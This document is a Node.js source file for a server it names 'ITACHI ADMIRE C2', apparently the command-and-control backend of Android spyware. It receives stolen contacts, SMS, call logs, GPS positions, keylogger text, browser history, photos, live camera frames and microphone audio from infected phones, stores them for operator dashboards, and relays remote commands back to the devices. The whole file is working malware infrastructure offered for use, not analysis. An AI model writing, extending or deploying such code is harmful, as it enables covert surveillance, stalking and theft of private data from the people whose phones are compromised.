// server.js — ITACHI ADMIRE C2
// Fix: WebSocketServer accepts all /ws/* paths (agent + dashboard) + wallpaper heartbeat + live data push

const express = require('express');
const http = require('http');
const path = require('path');
const fs = require('fs');
const { WebSocketServer } = require('ws');

const app = express();
const server = http.createServer(app);
const PORT = process.env.PORT || 10000;

app.use(express.json({ limit: '30mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// ---------- State ----------
const devices = new Map();
const pairingCodes = new Map();
const dashboardClients = new Map(); // deviceId -> Set<ws>
const globalDashboards = new Set();
const STATE_FILE = path.join(__dirname, 'state.json');

function getDevice(id) {
  if (!devices.has(id)) {
    devices.set(id, {
      id,
      device_name: id,
      model: 'Unknown',
      battery: 0,
      battery_status: '',
      network: '',
      sim1: '',
      sim2: '',
      android_ver: '',
      status: 'offline',
      wallpaper_url: null,
      wallpaper_b64: null,
      code: null,
      agentWs: null,
      pendingCommands: [],
      lastSeen: 0,
      data: {
        contacts: [], messages: [], notifications: [], calls: [],
        locations: [], keylog: [], files: [], apps: [], wifi: [],
        browser: [], usage: [], gallery: [], sim_alert: [], control: [],
        battery_info: null, sim_info: null
      }
    });
  }
  return devices.get(id);
}

function loadState() {
  try {
    const raw = fs.readFileSync(STATE_FILE, 'utf8');
    const j = JSON.parse(raw);
    for (const d of j.devices || []) {
      const dev = getDevice(d.id);
      Object.assign(dev, {
        device_name: d.device_name, model: d.model, battery: d.battery,
        battery_status: d.battery_status, network: d.network, sim1: d.sim1,
        sim2: d.sim2, android_ver: d.android_ver,
        wallpaper_url: d.wallpaper_url, wallpaper_b64: d.wallpaper_b64,
        code: d.code || dev.code, lastSeen: d.lastSeen || 0,
        data: { ...dev.data, ...(d.data || {}) }
      });
      if (d.code) pairingCodes.set(String(d.code), d.id);
    }
  } catch (_) {}
}

function saveState() {
  try {
    const out = { devices: [] };
    for (const [id, d] of devices) {
      out.devices.push({
        id, device_name: d.device_name, model: d.model, battery: d.battery,
        battery_status: d.battery_status, network: d.network, sim1: d.sim1,
        sim2: d.sim2, android_ver: d.android_ver,
        wallpaper_url: d.wallpaper_url, wallpaper_b64: d.wallpaper_b64,
        code: d.code, lastSeen: d.lastSeen, data: d.data
      });
    }
    fs.writeFileSync(STATE_FILE, JSON.stringify(out));
  } catch (_) {}
}

loadState();
setInterval(saveState, 15000);

app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*');
  res.header('Access-Control-Allow-Headers', 'Content-Type');
  res.header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  if (req.method === 'OPTIONS') return res.sendStatus(200);
  next();
});

function publicDevice(d) {
  return {
    id: d.id, device_name: d.device_name, model: d.model,
    battery: d.battery, battery_status: d.battery_status,
    network: d.network, sim1: d.sim1, sim2: d.sim2,
    android_ver: d.android_ver, status: d.status,
    wallpaper_url: d.wallpaper_url, wallpaper_b64: d.wallpaper_b64,
    last_seen: d.lastSeen
  };
}

// ---------- Ingest ----------
function ingestAgentMessage(dev, msg) {
  if (!msg || typeof msg !== 'object') return;
  const type = msg.type;

  if (type === 'heartbeat') {
    dev.model = msg.model || dev.model;
    dev.device_name = msg.device_name || msg.model || dev.device_name;
    dev.android_ver = msg.android_ver || dev.android_ver;
    dev.sim1 = msg.sim1 || dev.sim1;
    dev.network = msg.network || dev.network;
    if (typeof msg.battery === 'number') dev.battery = msg.battery;
    dev.battery_status = msg.battery_status || dev.battery_status;
    if (typeof msg.wallpaper_b64 === 'string' && msg.wallpaper_b64.length > 0) {
      dev.wallpaper_b64 = msg.wallpaper_b64;
    }
    pushDeviceState(dev);
    return;
  }

  if (type === 'frame') {
    broadcastFrame(dev.id, msg.stream || 'camera', msg.jpeg_b64);
    return;
  }

  if (type === 'audio') {
    broadcastAudio(dev.id, msg.pcm_b64, msg.sample_rate || 16000);
    return;
  }

  if (type === 'data') {
    const kind = msg.kind || 'notifications';
    const items = Array.isArray(msg.items) ? msg.items : [];
    routeKindItems(dev, kind, items);
    broadcastDataKind(dev.id, kind);
    return;
  }

  if (msg.kind) {
    routeKindItems(dev, msg.kind, [msg]);
    broadcastDataKind(dev.id, msg.kind);
  }
}

function routeKindItems(dev, kind, items) {
  switch (kind) {
    case 'contacts':
      for (const it of items) dev.data.contacts.push({
        name: it.name || '', phone: it.phone || '', summary: it.summary || ''
      });
      break;
    case 'messages':
    case 'sms':
      for (const it of items) dev.data.messages.push({
        sender: it.sender || it.from || '', from: it.from || it.sender || '',
        body: it.body || it.summary || '', ts: it.ts || Date.now()
      });
      break;
    case 'calls':
      for (const it of items) dev.data.calls.push({
        number: it.number || '', name: it.name || '', type: it.type || '',
        duration: it.duration || 0, ts: it.ts || Date.now()
      });
      break;
    case 'locations':
      for (const it of items) dev.data.locations.push({
        lat: it.lat || 0,
        lng: it.lng != null ? it.lng : (it.lon || 0),
        accuracy: it.acc != null ? it.acc : (it.accuracy || 0),
        ts: it.ts || Date.now()
      });
      break;
    case 'keylog':
    case 'keylogger':
      for (const it of items) dev.data.keylog.push({
        app_package: it.app_package || it.app || '',
        app: it.app || it.app_package || '',
        text: it.text || '', summary: it.summary || '', ts: it.ts || Date.now()
      });
      break;
    case 'files':
      for (const it of items) dev.data.files.push({
        name: it.name || '', path: it.path || '', summary: it.summary || ''
      });
      break;
    case 'apps':
      for (const it of items) dev.data.apps.push({
        name: it.name || '', package: it.package || '', blocked: !!it.blocked
      });
      break;
    case 'wifi':
      for (const it of items) dev.data.wifi.push({
        ssid: it.ssid || it.summary || '', bssid: it.bssid || '',
        summary: it.summary || ''
      });
      break;
    case 'browser':
      for (const it of items) dev.data.browser.push({
        title: it.title || '', url: it.url || '', summary: it.summary || ''
      });
      break;
    case 'usage':
      for (const it of items) dev.data.usage.push({
        app_name: it.app_name || it.name || '', package: it.package || '',
        seconds: it.seconds || 0
      });
      break;
    case 'gallery':
      for (const it of items) dev.data.gallery.push({
        kind: it.kind || 'photo',
        thumb_url: it.thumb_url || it.url || '',
        full_url: it.full_url || it.url || '',
        taken_at: it.taken_at || new Date().toISOString().slice(0, 10)
      });
      break;
    case 'sim_alert':
      for (const it of items) dev.data.sim_alert.push(it);
      break;
    case 'battery':
    case 'battery_info': {
      const it = items[0] || {};
      dev.data.battery_info = {
        level: it.level != null ? it.level : dev.battery,
        capacity: it.capacity || null,
        charging: it.charging != null ? !!it.charging : /Charging/i.test(dev.battery_status || ''),
        status: it.status || dev.battery_status || '',
        summary: it.summary || ''
      };
      break;
    }
    case 'sim':
    case 'sim_info': {
      const it = items[0] || {};
      dev.data.sim_info = {
        sim1: it.sim1 || dev.sim1 || 'Active',
        sim2: it.sim2 || dev.sim2 || '',
        network: it.network || dev.network || '',
        summary: it.summary || ''
      };
      if (it.sim1) dev.sim1 = it.sim1;
      if (it.sim2) dev.sim2 = it.sim2;
      if (it.network) dev.network = it.network;
      pushDeviceState(dev);
      break;
    }
    case 'control':
      for (const it of items) dev.data.control.push({ summary: it.summary || '', ts: it.ts || Date.now() });
      break;
    case 'flashlight':
    case 'telemetry':
      break;
    case 'notifications':
    case 'notif':
    default:
      for (const it of items) dev.data.notifications.push({
        package: it.pkg || it.app || '', app: it.app || it.pkg || '',
        title: it.title || '', text: it.text || '', summary: it.summary || '',
        ts: it.ts || Date.now()
      });
      break;
  }
  for (const k of Object.keys(dev.data)) {
    if (Array.isArray(dev.data[k]) && dev.data[k].length > 500) dev.data[k] = dev.data[k].slice(-500);
  }
}

// ---------- Broadcasts ----------
function dashboardsFor(deviceId) { return dashboardClients.get(deviceId) || new Set(); }

function broadcastDataKind(deviceId, kind) {
  const msg = JSON.stringify({ type: 'data', kind, deviceId });
  for (const ws of dashboardsFor(deviceId)) if (ws.readyState === 1) try { ws.send(msg); } catch (_) {}
  for (const ws of globalDashboards) if (ws.readyState === 1) try { ws.send(msg); } catch (_) {}
}

function broadcastFrame(deviceId, stream, jpeg_b64) {
  const msg = JSON.stringify({ type: 'frame', stream, jpeg_b64 });
  for (const ws of dashboardsFor(deviceId)) if (ws.readyState === 1) try { ws.send(msg); } catch (_) {}
  for (const ws of globalDashboards) if (ws.readyState === 1) try { ws.send(msg); } catch (_) {}
}

function broadcastAudio(deviceId, pcm_b64, sample_rate) {
  const msg = JSON.stringify({ type: 'audio', pcm_b64, sample_rate });
  for (const ws of dashboardsFor(deviceId)) if (ws.readyState === 1) try { ws.send(msg); } catch (_) {}
  for (const ws of globalDashboards) if (ws.readyState === 1) try { ws.send(msg); } catch (_) {}
}

function pushDeviceState(dev) {
  const stateMsg = JSON.stringify({ type: 'state', state: publicDevice(dev) });
  const updateMsg = JSON.stringify({ type: 'device_update', device: publicDevice(dev) });
  for (const ws of dashboardsFor(dev.id)) if (ws.readyState === 1) try { ws.send(stateMsg); } catch (_) {}
  for (const ws of globalDashboards) if (ws.readyState === 1) try { ws.send(updateMsg); } catch (_) {}
  for (const set of dashboardClients.values()) {
    for (const ws of set) if (ws.readyState === 1) try { ws.send(updateMsg); } catch (_) {}
  }
}

// ---------- Command dispatch ----------
function dispatchCommand(dev, command, payload) {
  const msg = { type: 'command', command, payload: payload || {} };
  if (dev.agentWs && dev.agentWs.readyState === 1) {
    try { dev.agentWs.send(JSON.stringify(msg)); return; } catch (_) {}
  }
  dev.pendingCommands.push({ command, payload: payload || {} });
}

// ---------- Agent REST ----------
app.post('/api/register-code', (req, res) => {
  const { deviceId, code } = req.body || {};
  if (!deviceId || !code) return res.status(400).json({ error: 'missing' });
  const dev = getDevice(deviceId);
  dev.code = String(code);
  pairingCodes.set(String(code), deviceId);
  pushDeviceState(dev);
  res.json({ ok: true });
});

app.post('/api/devices/:id/telemetry', (req, res) => {
  const dev = getDevice(req.params.id);
  ingestAgentMessage(dev, req.body);
  dev.lastSeen = Date.now();
  if (dev.status !== 'online') { dev.status = 'online'; pushDeviceState(dev); }
  res.json({ ok: true });
});

app.get('/api/devices/:id/poll', (req, res) => {
  const dev = getDevice(req.params.id);
  const cmds = dev.pendingCommands.slice();
  dev.pendingCommands.length = 0;
  res.json({ commands: cmds });
});

// ---------- Dashboard REST ----------
app.get('/api/devices', (req, res) => res.json([...devices.values()].map(publicDevice)));
app.get('/api/devices/:id/contacts', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.contacts : []); });
app.get('/api/devices/:id/messages', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.messages : []); });
app.get('/api/devices/:id/notifications', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.notifications : []); });
app.get('/api/devices/:id/calls', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.calls : []); });
app.get('/api/devices/:id/locations', (req, res) => { const d = devices.get(req.params.id); res.json(d ? [...d.data.locations].reverse() : []); });
app.get('/api/devices/:id/keylog', (req, res) => { const d = devices.get(req.params.id); res.json(d ? [...d.data.keylog].reverse() : []); });
app.get('/api/devices/:id/files', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.files : []); });
app.get('/api/devices/:id/apps', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.apps : []); });
app.get('/api/devices/:id/wifi', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.wifi : []); });
app.get('/api/devices/:id/browser', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.browser : []); });
app.get('/api/devices/:id/usage', (req, res) => { const d = devices.get(req.params.id); res.json(d ? d.data.usage : []); });
app.get('/api/devices/:id/gallery', (req, res) => {
  const d = devices.get(req.params.id);
  const kind = req.query.kind || 'photo';
  res.json(d ? d.data.gallery.filter(g => g.kind === kind) : []);
});
app.get('/api/devices/:id/battery', (req, res) => {
  const d = devices.get(req.params.id);
  if (!d) return res.json({ level: 0, capacity: null, charging: false, status: '' });
  const b = d.data.battery_info || {};
  res.json({
    level: b.level != null ? b.level : (d.battery || 0),
    capacity: b.capacity || null,
    charging: b.charging != null ? !!b.charging : /Charging/i.test(d.battery_status || ''),
    status: b.status || d.battery_status || ''
  });
});
app.get('/api/devices/:id/sim', (req, res) => {
  const d = devices.get(req.params.id);
  if (!d) return res.json({ sim1: '', sim2: '', network: '' });
  const si = d.data.sim_info || {};
  res.json({
    sim1: si.sim1 || d.sim1 || '',
    sim2: si.sim2 || d.sim2 || '',
    network: si.network || d.network || ''
  });
});

app.post('/api/devices/:id/command', (req, res) => {
  const dev = devices.get(req.params.id);
  if (!dev) return res.status(404).json({ error: 'no device' });
  const body = req.body || {};
  const cmd = body.type || body.command;
  const payload = body.payload || {};
  if (!cmd) return res.status(400).json({ error: 'no command' });
  dispatchCommand(dev, cmd, payload);
  res.json({ ok: true });
});

app.post('/api/pair', (req, res) => {
  const { code } = req.body || {};
  const id = pairingCodes.get(String(code));
  if (!id) return res.status(404).json({ error: 'invalid code' });
  res.json({ deviceId: id });
});

// ---------- Debug ----------
app.get('/api/debug', (req, res) => {
  const out = [];
  for (const [id, d] of devices) {
    out.push({
      id,
      status: d.status,
      agentWs: d.agentWs ? d.agentWs.readyState : 0,
      dashboards: (dashboardClients.get(id)?.size || 0),
      lastSeen: d.lastSeen ? new Date(d.lastSeen).toISOString() : null,
      pending: d.pendingCommands.length,
      dataCounts: Object.fromEntries(
        Object.entries(d.data).map(([k, v]) => [k, Array.isArray(v) ? v.length : (v ? 1 : 0)])
      )
    });
  }
  res.json({ devices: out, globalDashboards: globalDashboards.size });
});

// ---------- WebSocket (NO path filter — accepts /ws/*) ----------
const wss = new WebSocketServer({ server });

wss.on('connection', (ws, req) => {
  const url = new URL(req.url, 'http://localhost');
  const deviceId = url.searchParams.get('device_id');
  const isAgent = req.url.startsWith('/ws/agent');
  const isDashboard = req.url.startsWith('/ws/dashboard');

  if (isAgent) {
    const id = deviceId || 'device-01';
    const dev = getDevice(id);
    dev.agentWs = ws;
    dev.status = 'online';
    dev.lastSeen = Date.now();
    console.log(`[agent] connected: ${id}`);
    pushDeviceState(dev);

    ws.on('message', (raw) => {
      dev.lastSeen = Date.now();
      try {
        const msg = JSON.parse(raw.toString());
        ingestAgentMessage(dev, msg);
      } catch (_) {}
    });

    ws.on('close', () => {
      console.log(`[agent] disconnected: ${id}`);
      if (dev.agentWs === ws) {
        dev.agentWs = null;
        dev.status = 'offline';
        pushDeviceState(dev);
      }
    });
    ws.on('error', () => {});
    return;
  }

  if (isDashboard) {
    const id = deviceId || null;
    if (id) {
      if (!dashboardClients.has(id)) dashboardClients.set(id, new Set());
      dashboardClients.get(id).add(ws);
      console.log(`[dash] connected: ${id}`);
      if (devices.has(id)) {
        ws.send(JSON.stringify({ type: 'state', state: publicDevice(devices.get(id)) }));
      }
    } else {
      globalDashboards.add(ws);
      console.log(`[dash] connected: global`);
    }

    ws.on('close', () => {
      if (id) {
        console.log(`[dash] disconnected: ${id}`);
        const set = dashboardClients.get(id);
        if (set) { set.delete(ws); if (set.size === 0) dashboardClients.delete(id); }
      } else {
        globalDashboards.delete(ws);
      }
    });

    ws.on('message', (raw) => {
      try {
        const m = JSON.parse(raw.toString());
        if (m.type === 'command' && m.deviceId) {
          const dev = devices.get(m.deviceId);
          if (dev) dispatchCommand(dev, m.command, m.payload || {});
        }
      } catch (_) {}
    });
    ws.on('error', () => {});
    return;
  }

  console.log(`[ws] unknown path: ${req.url}`);
  ws.close(1008, 'bad path');
});

server.listen(PORT, () => {
  console.log(`ITACHI ADMIRE C2 on :${PORT}`);
});
